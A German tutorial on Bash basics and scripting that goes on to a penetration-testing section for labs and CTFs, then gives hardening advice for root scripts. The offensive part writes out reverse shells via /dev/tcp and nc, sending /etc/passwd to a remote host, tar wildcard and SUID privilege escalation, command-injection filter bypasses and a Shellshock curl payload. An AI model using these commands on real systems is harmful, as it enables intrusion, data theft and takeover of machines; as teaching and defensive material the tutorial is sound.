---
title: "Bash erklärt: Befehle, Scripting und Einsatz im Pentest"
description: "Bash erklärt: was die Shell ist, Befehle, Scripts mit if, for und Arrays. Dazu Reverse Shells und Fehler, die zu root führen, und wie Scripts sicher werden."
image: /bash-linux-guida-completa.webp
draft: false
date: 2027-01-01
categories:
  - linux
subcategories:
  - filesystem
tags:
  - bash
  - shell
  - linux
  - terminale
  - sysadmin
slug: bash
keyword: bash
ai_label: translated
---
**Bash ist die meistgenutzte Shell unter Linux: das Programm, das Befehle aus dem Terminal liest und ausführt.** Hier startest du bei den Grundbefehlen und schreibst am Ende echte Scripts. Danach folgt die offensive Seite: Reverse Shells, Root-Scripts, die sich ausnutzen lassen, und Filter, die du im Labor umgehen kannst. Am Schluss zeigen wir, wie du diese Lücken schließt.

## Was ist Bash?

Bash ist ein Programm, das einen Befehl liest, ihn ausführt und dir das Ergebnis zeigt. Der Name steht für **Bourne-Again Shell**. Ein solches Programm heißt **Shell**, und Bash ist die unter Linux am häufigsten genutzte: Du findest sie schon installiert auf Ubuntu, Debian, Kali und fast überall sonst.

Bash ist auch eine Sprache. Die Befehle, die du von Hand tippst, kannst du in eine Textdatei packen, Bedingungen und Wiederholungen dazuschreiben und alles auf einmal starten. Diese Datei ist ein **Bash-Script**.

### Unterschied zwischen Terminal, Shell und Bash

Das sind drei verschiedene Dinge, die man gemeinsam öffnet, deshalb verwechselt man sie leicht:

![Vom Befehl, den du schreibst, zum System, das ihn ausführt](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM3NyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90O1Rlcm1pbmFsIHwgRGFzIEZlbnN0ZXIsIGluIGRlbSBkdSBzY2hyZWlic3QgdW5kIGxpZXN0JnF1b3Q7LCAmcXVvdDtCYXNoIHwgRGllIFNoZWxsOiB2ZXJzdGVodCBkZW4gQmVmZWhsIHVuZCBzdGFydGV0IGlobiZxdW90OywgJnF1b3Q7TGludXggfCBEYXMgU3lzdGVtLCBkYXMgZGFzIFByb2dyYW1tIGF1c2bDvGhydCZxdW90O11dIj4KICA8ZGVmcz4KICAgIDxtYXJrZXIgaWQ9ImFycm93IiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmZmZmZmIi8+CiAgICA8L21hcmtlcj4KICAgIDxtYXJrZXIgaWQ9ImFycm93UmVkIiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmYwMTAzIi8+CiAgICA8L21hcmtlcj4KICA8L2RlZnM+CiAgPHJlY3Qgd2lkdGg9IjU2MCIgaGVpZ2h0PSIzNzciIGZpbGw9IiM2YjAwMDEiLz4KICA8cmVjdCB4PSIyNCIgeT0iMjQiIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNjIiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjQiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPjEuIFRlcm1pbmFsPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iODgiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPkRhcyBGZW5zdGVyLCBpbiBkZW0gZHUgc2NocmVpYnN0IHVuZCBsaWVzdDwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMTA3IiB4Mj0iMjgwIiB5Mj0iMTQ1IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNCIgeT0iMTQ3IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjE4NSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gQmFzaDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjIxMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+RGllIFNoZWxsOiB2ZXJzdGVodCBkZW4gQmVmZWhsIHVuZCBzdGFydGV0IGlobjwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMjMwIiB4Mj0iMjgwIiB5Mj0iMjY4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNCIgeT0iMjcwIiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjMwOCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+My4gTGludXg8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSIzMzQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPkRhcyBTeXN0ZW0sIGRhcyBkYXMgUHJvZ3JhbW0gYXVzZsO8aHJ0PC90ZXh0Pgo8L3N2Zz4K)

Das Terminal ist der Bildschirm, die Shell ist das Programm, das dir zuhört, und Bash ist eine von mehreren möglichen Shells. Um herauszufinden, welche du gerade nutzt:

```bash
# Die Shell, die deinem Benutzer zugewiesen ist
echo $SHELL

# Die Bash-Version
bash --version
```

### Zsh vs. Bash: die Unterschiede

| Shell | Wo du sie findest | Wofür sie wichtig ist |
| --- | --- | --- |
| Bash | Fast alle Linux-Distributionen | Die normale Wahl für Scripts |
| sh | Überall: Auf Ubuntu ist es ein Link auf `dash` | Einfache Scripts und abgespeckte Systeme |
| Zsh | macOS und Kali Linux | Bequem für die interaktive Nutzung, mit mehr Vorschlägen |

Der Unterschied, der dich wirklich ausbremst, ist der zwischen Bash und `sh`. Arrays, doppelte eckige Klammern `[[ ]]` und Verbindungen mit `/dev/tcp` gibt es in `dash` nicht. Wenn ein Befehl aus einer Anleitung ohne ersichtlichen Grund fehlschlägt, wird er oft von `sh` gelesen: Tippe `bash` und probier es erneut.

Oh My Bash und Oh My Zsh sind keine anderen Shells. Das sind Sammlungen von Themes und Kürzeln, die du zu der Shell dazuinstallierst, die du schon hast.

### Git Bash und Bash unter Windows

Unter Windows hast du zwei Wege, und sie dienen unterschiedlichen Zwecken.

- **Git Bash** kommt mit Git for Windows. Es ist eine Emulation: Du hast Git und die gängigsten Befehle, arbeitest aber immer unter Windows. Geeignet für Repositories und kleine Scripts.
- **WSL** installiert ein echtes Linux in Windows, standardmäßig Ubuntu. Das ist die richtige Wahl, um Bash zu lernen und für Sicherheitswerkzeuge.

Für WSL öffnest du PowerShell als Administrator, führst diesen Befehl aus und startest neu:

```powershell
wsl --install
```

### Git Bash: Download und erste Schritte

Lade für Git Bash das Paket Git for Windows von `gitforwindows.org` herunter, oder installiere es direkt aus der PowerShell:

```powershell
winget install --id Git.Git -e --source winget
```

Öffne danach **Git Bash** im Startmenü oder per Rechtsklick auf einen Ordner. Am Anfang stolpert man über zwei Dinge: Laufwerke schreibt man anders, deshalb wird `C:\Users` zu `/c/Users`, und zum Einfügen nimmst du Umschalt+Einfg statt Strg+V.

```bash
cd /c/Users
ls -la
git --version
```

Bei einem Test auf einem Windows-Rechner suchst du nach dieser Installation: Sie bringt `bash`, `ssh` und `curl` mit, echte Programme, die das Unternehmen bereits freigegeben hat.

## Bash-Befehle, die du zuerst brauchst

Mit diesen Bash-Befehlen bewegst du dich im System, liest Dateien und findest, was du brauchst:

| Befehl | Was er tut |
| --- | --- |
| `pwd` | Zeigt, in welchem Ordner du bist |
| `ls -la` | Listet Dateien auf, auch versteckte, mit Rechten |
| `cd /etc` | Wechselt in einen Ordner |
| `cat file.txt` | Zeigt eine Datei an |
| `cp`, `mv`, `rm` | Kopieren, verschieben, löschen |
| `grep testo file.txt` | Sucht einen Text in einer Datei |
| `chmod +x script.sh` | Macht eine Datei ausführbar |
| `man bash` | Öffnet das Handbuch von Bash |

Bei `rm` gibt es keinen Papierkorb: Was du löschst, ist weg. Die komplette Sammlung steht in der Liste der 100 meistgenutzten Linux-Befehle.

### Pipes und Umleitungen: Befehle verbinden

Die **Pipe** (`|`) gibt das Ergebnis eines Befehls an den nächsten weiter. Die **Umleitung** (`>`) schreibt es in eine Datei. Drei Kanäle haben eine Nummer: 0 ist die Eingabe, 1 das Ergebnis, 2 die Fehler.

```bash
# Nur die Zeilen, die bash enthalten
cat /etc/passwd | grep bash

# Speichert das Ergebnis (überschreibt die Datei)
ls > list.txt

# Hängt am Ende an, ohne zu löschen
ls >> list.txt

# Ergebnis und Fehler in derselben Datei
ls /etc /missing > all.txt 2>&1

# Verwirft die Fehler
find / -name "*.conf" 2>/dev/null
```

Zum Verketten: `&&` führt den zweiten Befehl nur aus, wenn der erste klappt, `||` nur, wenn er scheitert, `;` in jedem Fall.

## Bash-Scripting: dein erstes Script

Für Bash-Scripting legst du eine Datei `hello.sh` mit diesem Inhalt an:

```bash
#!/bin/bash
# Grüßt die angegebene Person
name="$1"
echo "Hello $name"
```

Die erste Zeile heißt **Shebang** und legt fest, mit welchem Programm die Datei gelesen wird: `/bin/bash` ist der Pfad zu Bash. Zeilen, die mit `#` beginnen, sind Kommentare. `$1` ist das erste Wort, das du nach dem Scriptnamen schreibst. Mach es ausführbar und starte es:

```bash
chmod +x hello.sh
./hello.sh Marta
```

```text
Hello Marta
```

Das `./` ist nötig, weil Bash Programme nur in den Ordnern sucht, die in der Variable `PATH` stehen, und der Ordner, in dem du gerade bist, meistens nicht dabei ist.

### Variablen, Anführungszeichen und Eingaben

Eine Variable legst du ohne Leerzeichen um das Gleichheitszeichen an und liest sie mit dem Dollarzeichen. Die Anführungszeichen bestimmen, wie sie behandelt wird:

```bash
name="Hackita"

# Ausgabe: Hello Hackita
echo "Hello $name"

# Ausgabe: Hello $name
echo 'Hello $name'

# Das Ergebnis eines Befehls in einer Variable
today=$(date +%F)

# Fragt den Benutzer des Scripts nach einem Wert
read -rp "Address: " ip
```

Gewöhn dir an, immer `"$name"` zu schreiben, mit doppelten Anführungszeichen. Ohne sie wird ein Name mit Leerzeichen zu zwei Namen. In unserem Test hat `ls` bei `report finale.txt` nach zwei verschiedenen Dateien gesucht und keine gefunden. Weiter unten siehst du, dass derselbe Fehler einem Angreifer eine Tür öffnen kann.

### Bash-Arrays: Listen in einer Variable

Ein Bash-Array ist eine Liste in einer einzigen Variable. Gezählt wird ab null:

```bash
hosts=(web01 web02 db01)

# Das erste Element: web01
echo "${hosts[0]}"

# Anzahl: 3
echo "${#hosts[@]}"

for host in "${hosts[@]}"; do
  echo "$host"
done
```

### Bash if, elif und else

Beim Bash-if ist das Leerzeichen nach `[[` und vor `]]` Pflicht. Wenn ein `if` nicht läuft, ist das das Erste, was du prüfst.

```bash
file="$1"

if [[ -f "$file" ]]; then
  echo "It is a file"
elif [[ -d "$file" ]]; then
  echo "It is a folder"
else
  echo "Not found"
fi
```

| Bedingung | Wahr, wenn |
| --- | --- |
| `-f` | Die Datei existiert und ist eine normale Datei |
| `-d` | Sie existiert und ist ein Ordner |
| `-z` | Der Text ist leer |
| `==` und `!=` | Die Texte sind gleich oder verschieden |
| `-eq`, `-gt`, `-lt` | Zahlen: gleich, größer, kleiner |

### Bash for-Loop, while-Loop und until

Der Bash for-Loop (`for`) wiederholt für jedes Element, while (`while`) läuft, solange eine Bedingung wahr ist, until (`until`), bis sie wahr wird:

```bash
# Zehn Durchläufe
for i in {1..10}; do
  echo "$i"
done

# Jede Textdatei im Ordner
for f in *.txt; do
  echo "$f"
done

# Eine Datei, Zeile für Zeile gelesen
while IFS= read -r host; do
  echo "$host"
done < hosts.txt

# Bis null
n=3
until [[ $n -eq 0 ]]; do
  n=$((n-1))
done
```

Schreib nicht `for f in $(ls *.txt)`: Eine Datei mit Leerzeichen im Namen wird in zwei geteilt. `*.txt` allein macht das Richtige.

### Bash-Funktionen

Eine Bash-Funktion gibt einer Gruppe von Befehlen einen Namen. Innen ist `$1` der erste Wert, den du ihr übergibst, und `local` begrenzt die Variable auf die Funktion:

```bash
greet() {
  local name="$1"
  echo "Hello $name"
}

greet Marta
```

### Bash set, trap und Exit-Code: bei Fehlern anhalten

Mit Bash set wird ein Script vorsichtiger. Jeder Befehl endet mit einer Zahl, dem **Exit-Code**: 0 heißt erfolgreich, alles andere ist ein Problem. Lesen kannst du ihn mit `echo $?`. Ohne Vorkehrungen macht Bash nach einem Fehler einfach weiter. Diese Zeilen am Anfang des Scripts ändern das:

```bash
#!/bin/bash
set -euo pipefail

tmp=$(mktemp)
trap 'rm -f "$tmp"' EXIT
```

- `-e` hält beim ersten fehlgeschlagenen Befehl an, mit Ausnahmen wie Befehlen innerhalb eines `if`.
- `-u` hält an, wenn du eine Variable verwendest, die es nicht gibt.
- `pipefail` bemerkt Fehler mitten in einer Pipe: Ohne diese Option gilt `false | true` als erfolgreich.
- `trap ... EXIT` löscht die temporäre Datei, egal wie es ausgeht.

Bevor du ein Script benutzt, lass es mit `shellcheck script.sh` von **ShellCheck** prüfen: Das Tool findet fehlende Anführungszeichen von allein. Um jede Zeile beim Ausführen zu sehen, nimm `bash -x script.sh`.

## Bash im Penetrationstest

Auf einem gehackten Linux-Server ist Bash fast immer vorhanden, und allein das Vorhandensein löst keinen Alarm aus. Deshalb ist es das erste Werkzeug von Angreifern: MITRE listet das als Technik T1059.004. Die folgenden Befehle sind für Labore, CTFs und schriftlich autorisierte Tests gedacht.

### Reverse Shell mit Bash

Bei einer **Reverse Shell** ist es die angegriffene Maschine, die sich mit deiner verbindet. Das klappt oft, weil Firewalls eingehende Verbindungen stärker kontrollieren als ausgehende.

![Reverse Shell: Die angegriffene Maschine öffnet die Verbindung](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDMyMCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtBbmdyZWlmZXIgfCBBbmdlZ3JpZmZlbmVyIFNlcnZlciZxdW90OywgJnF1b3Q7ISAyICZndDsgMSB8IMOWZmZuZXQgZWluZSBWZXJiaW5kdW5nIHp1bSBBbmdyZWlmZXImcXVvdDssICZxdW90OzEgJmd0OyAyIHwgU2NoaWNrdCBlaW5lbiBCZWZlaGwsIHp1bSBCZWlzcGllbCBpZCZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBHaWJ0IGRhcyBFcmdlYm5pcyB6dXLDvGNrJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjMyMCIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSI3NSIgeDI9IjE0NiIgeTI9IjMwOCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0MTQiIHkxPSI3NSIgeDI9IjQxNCIgeTI9IjMwOCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjgyLjcxODgiIHk9Ijg5IiB3aWR0aD0iMzk0LjU2MiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+MS4gw5ZmZm5ldCBlaW5lIFZlcmJpbmR1bmcgenVtIEFuZ3JlaWZlcjwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMTM4IiB4Mj0iMTUwIiB5Mj0iMTM4IiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSI4Ny4zNDEyIiB5PSIxNjIiIHdpZHRoPSIzODUuMzE4IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTg0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBTY2hpY2t0IGVpbmVuIEJlZmVobCwgenVtIEJlaXNwaWVsIGlkPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIyMTEiIHgyPSI0MTAiIHkyPSIyMTEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjEzOS4zNDMiIHk9IjIzNSIgd2lkdGg9IjI4MS4zMTQiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIyNTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIEdpYnQgZGFzIEVyZ2VibmlzIHp1csO8Y2s8L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjI4NCIgeDI9IjE1MCIgeTI9IjI4NCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxNDYiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkFuZ3JlaWZlcjwvdGV4dD4KICA8cmVjdCB4PSIyODgiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0MTQiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkFuZ2VncmlmZmVuZXIgU2VydmVyPC90ZXh0Pgo8L3N2Zz4K)

Starte zuerst einen Listener und führ dann die zweite Zeile auf dem Ziel aus:

```bash
# Auf deinem Rechner
nc -lvnp <PORT>

# Auf dem Ziel
bash -c 'bash -i >& /dev/tcp/<IP>/<PORT> 0>&1'
```

```text
Listening on 0.0.0.0 4444
Connection received on 127.0.0.1 38740
bash: no job control in this shell
prova@vm:~$ id
uid=30033(prova) gid=30033(prova) groups=30033(prova)
```

`/dev/tcp` ist keine Datei: Bash öffnet bei diesem Pfad eine Verbindung. `>&` schickt Ergebnisse und Fehler dorthin, `0>&1` holt von dort die Befehle. Das äußere `bash -c` ist nötig, weil der Befehl oft von `sh` gelesen wird, das so antwortet:

```text
sh: 1: cannot create /dev/tcp/127.0.0.1/8099: Directory nonexistent
```

Wenn Bash nicht da ist, aber `nc`, nimm eine benannte Pipe:

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <IP> <PORT> >/tmp/f
```

Kommt nichts an, probier einen Port, der normalerweise ausgehend erlaubt ist, etwa 443 oder 80.

### Shell stabilisieren (TTY)

Die frisch erhaltene Shell ist unbequem: Strg+C beendet sie, `su` startet manchmal nicht, und die Pfeiltasten funktionieren nicht. Ihr fehlt ein **TTY**, also ein echtes Terminal. So gibst du ihr eins:

1. Auf dem Ziel: `python3 -c 'import pty; pty.spawn("/bin/bash")'`. Ohne Python: `script /dev/null -qc /bin/bash`.
2. Drück Strg+Z, um die Shell anzuhalten, und geh zurück auf deine Maschine.
3. Auf deiner Maschine: `stty raw -echo; fg`. Drück Enter.
4. Auf dem Ziel: `export TERM=xterm-256color`, dann `stty rows <ROWS> columns <COLUMNS>` mit den Werten, die dir `stty size` in einem zweiten eigenen Terminal anzeigt.

### Ports und Dateien ohne Installation

Auf dem Ziel fehlt [Nmap](/de/artikel/nmap/) meistens. Bash kann auch ohne Hilfsprogramm einen Port testen und eine Datei schicken:

```bash
# Offene Ports auf einem internen Rechner
for p in 22 80 443 445 3306 8080; do
  timeout 1 bash -c "echo > /dev/tcp/<IP>/$p" 2>/dev/null && echo "$p open"
done

# Auf deinem Rechner: Du empfängst
nc -lvnp <PORT> > loot.txt

# Auf dem Ziel: Du sendest
cat /etc/passwd > /dev/tcp/<IP>/<PORT>
```

Die Übertragung läuft unverschlüsselt. In einem echten Test kopierst du Kundendaten nur dann, wenn der Vertrag es vorsieht, und dann verschlüsselt.

### Was du direkt nach dem Einstieg suchst

Drei schnelle Checks, bevor du laute Tools startest:

```bash
# In die Befehlszeile geschriebene Passwörter
grep -Ein "pass|-p|ssh |token|key" ~/.bash_history

# Script, das du ändern kannst
find / -type f -name "*.sh" -writable 2>/dev/null

# Was du als root starten kannst
sudo -l
find / -perm -4000 -type f 2>/dev/null
```

Oft ist die Historie der kürzeste Weg. In unserem Laborbeispiel:

```text
2:mysql -u root -pEstate2024 clienti
3:ssh deploy@10.0.0.7
```

Ein Passwort und ein weiterer Server zum Ausprobieren. Für eine vollständige Suche geh weiter zur Enumeration unter Linux oder zu LinPEAS.

### Vom fehlerhaften Script zu root

Wenn root ein Script ausführt, über `sudo` oder aus einem Cron-Job, ist jeder Fehler darin eine mögliche Rechteausweitung. Achte beim Lesen auf diese sechs Fälle. Wir haben alle unter Bash 5.2 ausprobiert:

| Was du findest | Was du damit machst |
| --- | --- |
| `[[ $SECRET == $input ]]` ohne Anführungszeichen | Gib `*` als Passwort ein, und du kommst rein |
| `eval` mit einem eigenen Wert | Hänge `; id` an, und es wird ausgeführt |
| `[[ "$n" -eq 0 ]]` mit einem eigenen Wert | `a[$(id >&2)]` führt `id` aus |
| Ein Befehl ohne vollen Pfad | Leg deinen eigenen Befehl in einen Ordner, der in `PATH` vorne steht |
| `tar czf backup.tgz *` in einem Ordner, in den du schreiben kannst | Du legst Dateien mit Namen an, die `tar` als Optionen liest |
| Ein Script, das du ändern kannst | Füg eine Zeile hinzu und warte |

Der erste Fall verdient Aufmerksamkeit, weil er wie korrekter Code aussieht:

```bash
#!/bin/bash
read -rsp "Password: " input; echo
if [[ $SECRET == $input ]]; then
  echo "access granted"
fi
```

In `[[ ]]` ist das, was ohne Anführungszeichen rechts von `==` steht, ein Muster, und `*` heißt „beliebiger Text“. Mit `*` sind wir reingekommen. Es kommt noch schlimmer: `S*` wird akzeptiert, `A*` nicht. Probierst du Buchstabe für Buchstabe, bekommst du das ganze Passwort heraus. Abhilfe schaffen zwei Anführungszeichen: `"$input"`.

Für den Wildcard-Trick mit `tar` führst du in dem Ordner, den root sichern wird, Folgendes aus:

```bash
echo 'id > /tmp/proof.txt' > run.sh
echo > '--checkpoint=1'
echo > '--checkpoint-action=exec=bash run.sh'
```

Bash ersetzt `*` durch die Dateinamen, und `tar` hält zwei dieser Namen für Optionen. Verwendet das Script `./*`, funktioniert der Trick nicht. Die weiteren Wege stehen im Leitfaden zur Privilege Escalation unter Linux.

### Bash mit SUID und sudo

**SUID** ist ein Recht, das ein Programm mit den Rechten seines Besitzers laufen lässt. Hat `bash` dieses Recht und gehört root, genügt dieser Befehl:

```bash
# Bash mit SUID
bash -p

# Bash, von sudo erlaubt
sudo bash
```

```text
uid=30033(prova) gid=30033(prova) euid=0(root) groups=30033(prova)
```

Entscheidend ist `euid=0`: Du handelst als root. Ohne `-p` verzichtet Bash selbst auf diese Rechte, und du bleibst der Benutzer von vorher. Das ist der typische Fehler von Leuten, die die richtige Datei finden und glauben, sie funktioniere nicht. Für weitere ausnutzbare Programme gibt es GTFOBins.

### Filter einer Command Injection umgehen

Wenn eine Website deinen Text an eine Shell weitergibt, aber Leerzeichen oder bestimmte Wörter blockiert, akzeptiert Bash viele Schreibweisen desselben Befehls:

```bash
cat${IFS}/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
c'a't /etc/passwd
w\ho\ami
echo <BASE64> | base64 -d | bash
```

`${IFS}` enthält das Leerzeichen, Anführungszeichen und Backslashes verschwinden vor der Ausführung. Für die Verteidigung ist die Lehre klar: Eine Liste verbotener Wörter reicht nicht. Der Text des Nutzers darf gar nicht erst an eine Shell gelangen.

### Aus einer eingeschränkten Shell ausbrechen (rbash)

`rbash` ist Bash mit Verboten: kein `cd`, kein `/` in Befehlsnamen, keine Umleitungen. Schau, was dir mit `compgen -c` und `echo $PATH` noch bleibt. Steht unter den erlaubten Befehlen eine andere Shell, enden die Verbote dort:

```bash
bash

# Direkt beim SSH-Login
ssh user@<IP> -t "bash --noprofile"
```

Das gilt ebenso für Programme, aus denen sich eine Shell öffnen lässt, etwa `vim` oder `less`.

### Shellshock (CVE-2014-6271)

Bis zur Version 4.3 führte Bash die versteckten Befehle aus, die am Ende einer Umgebungsvariable standen. Schon eine CGI-Webseite (eine alte Art, ein Script auf einer Website antworten zu lassen) genügte, um den Server zu steuern. Heute findest du es noch auf nie aktualisierten Geräten und in CTFs.

```bash
# Prüfung auf dem Rechner: Erscheint VULNERABLE, ist er angreifbar
env x='() { :;}; echo VULNERABLE' bash -c 'echo test'

# Prüfung von außen
nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status.sh <IP>

# Ausführung eines Befehls
curl -H 'User-Agent: () { :; }; echo; /usr/bin/id' http://<IP>/cgi-bin/status.sh
```

In einer aktuellen Version gibt der erste Befehl nur `test` aus.

## Verteidigung: sichere Scripts und Kontrollen

Fast alle Angriffe oben beginnen mit einem Script, das in Eile geschrieben wurde. Für Scripts, die als root laufen:

- **Anführungszeichen um jede Variable**, auch rechts von `==`.
- **Kein `eval`** mit Werten, die von außen kommen.
- **Prüf Zahlen**, bevor du sie verwendest: `case "$n" in ""|*[!0-9]*) exit 1;; esac`.
- **Volle Pfade** für Befehle, oder `PATH=/usr/bin:/bin` in den ersten Zeilen.
- **`./*` statt `*`**, wenn du Dateien an einen Befehl übergibst.
- **Rechte**: Script und Ordner müssen root gehören und nur von root änderbar sein.
